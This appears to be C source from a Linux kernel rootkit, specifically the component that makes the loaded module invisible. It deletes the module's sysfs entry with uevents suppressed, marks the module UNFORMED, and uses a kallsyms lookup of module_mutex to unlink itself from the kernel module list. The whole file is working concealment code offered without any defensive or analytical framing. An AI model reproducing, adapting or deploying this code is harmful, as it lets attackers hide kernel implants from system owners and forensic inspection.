// SPDX-License-Identifier: GPL-2.0
/*
 * Cold-boot resident module visibility removal (sysfs, uevent, kobject, list).
 */

#include <linux/atomic.h>
#include <linux/jiffies.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/limits.h>
#include <linux/list.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/notifier.h>
#include <linux/rculist.h>
#include <linux/rcupdate.h>
#include <linux/workqueue.h>

#include "rz_kernel.h"

bool rz_module_hidden;

static struct notifier_block rz_module_state_notifier;
static bool rz_notifier_registered;
static struct delayed_work rz_hide_finalize_work;
static bool rz_hide_work_init;
static atomic_t rz_hide_finalizing = ATOMIC_INIT(0);

static void rz_hide_finalize_fn(struct work_struct *work) {
    struct mutex *mod_mutex;

    (void)work;

    if (READ_ONCE(rz_notifier_registered)) {
        unregister_module_notifier(&rz_module_state_notifier);
        WRITE_ONCE(rz_notifier_registered, false);
    }

    mod_mutex = (struct mutex *)rz_kallsyms_lookup("module_mutex");
    if (mod_mutex) {
        mutex_lock(mod_mutex);
        if (!list_empty(&THIS_MODULE->list))
            list_del_rcu(&THIS_MODULE->list);
        mutex_unlock(mod_mutex);

        synchronize_rcu();
        INIT_LIST_HEAD(&THIS_MODULE->list);
    }
}

static int rz_module_on_state(struct notifier_block *nb, unsigned long action,
                              void *data) {
    (void)nb;

    if (READ_ONCE(rz_module_hidden) && action == MODULE_STATE_LIVE &&
        data == THIS_MODULE) {
        WRITE_ONCE(THIS_MODULE->state, MODULE_STATE_UNFORMED);
        if (atomic_cmpxchg(&rz_hide_finalizing, 0, 1) == 0)
            schedule_delayed_work(&rz_hide_finalize_work,
                                  msecs_to_jiffies(200));
        return NOTIFY_OK;
    }

    return NOTIFY_DONE;
}

int rz_module_hide_prepare(void) {
    struct kobject *kobj = &THIS_MODULE->mkobj.kobj;
    int ret;

    if (READ_ONCE(rz_module_hidden)) return 0;

    INIT_DELAYED_WORK(&rz_hide_finalize_work, rz_hide_finalize_fn);
    rz_hide_work_init = true;

    rz_module_state_notifier.notifier_call = rz_module_on_state;
    rz_module_state_notifier.priority = INT_MIN;
    ret = register_module_notifier(&rz_module_state_notifier);
    if (ret) return ret;
    WRITE_ONCE(rz_notifier_registered, true);

    if (kobj->state_in_sysfs) {
        kobj->uevent_suppress = 1;
        kobject_del(kobj);
    }

    WRITE_ONCE(THIS_MODULE->state, MODULE_STATE_UNFORMED);
    WRITE_ONCE(rz_module_hidden, true);
    return 0;
}

void rz_module_hide_exit(void) {
    if (rz_hide_work_init) {
        cancel_delayed_work_sync(&rz_hide_finalize_work);
        rz_hide_work_init = false;
    }
    if (READ_ONCE(rz_notifier_registered)) {
        unregister_module_notifier(&rz_module_state_notifier);
        WRITE_ONCE(rz_notifier_registered, false);
    }
}
